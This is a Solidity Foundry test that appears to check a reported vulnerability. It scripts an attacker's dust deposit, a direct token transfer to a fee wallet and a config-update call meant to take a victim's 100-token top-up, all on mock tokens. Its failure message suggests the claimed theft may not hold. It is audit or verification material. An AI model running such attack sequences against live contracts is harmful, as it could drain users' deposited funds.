// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9103_L01_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        mockToken.mint(attacker, 1000e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // 1. attacker dust first deposit
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 1);

        // 2. attacker direct-transfers X to fee wallet to "inflate the pool"
        vm.prank(attacker);
        mockToken.transfer(feeWallet, 200e18);

        // 3. victim tops up 100e18
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        // attacker creates its own agent (pays 100e18 create cost from own balance)
        vm.prank(attacker);
        bytes32 pid = keccak256("attacker project");
        bytes32 reqId = blueprint.createAgentWithToken(
            pid, "proposal", address(0), "https://server", address(mockToken)
        );

        // worker picks up so config update is allowed
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);

        uint256 attackerBalBefore = mockToken.balanceOf(attacker);

        // 4. extraction leg: updateWorkerDeploymentConfig
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfig(address(mockToken), pid, reqId, "new config");

        uint256 attackerBalBeforePlusCost = attackerBalBefore - 50e18;
        uint256 afterBal = mockToken.balanceOf(attacker);

        // Claimed impact: attacker's 1-wei share lets it consume victim's 100e18 top-up,
        // i.e. the update costs the attacker nothing (or even profits) beyond its true 1 wei.
        // Harmful outcome asserted: attacker's balance after is greater than before minus the
        // legitimate 50e18 update cost (i.e. it extracted the victim's 100e18 top-up).
        assertTrue(
            afterBal > attackerBalBeforePlusCost,
            "no theft: userTopUpMp is plain per-user accounting, no share inflation"
        );
    }
}
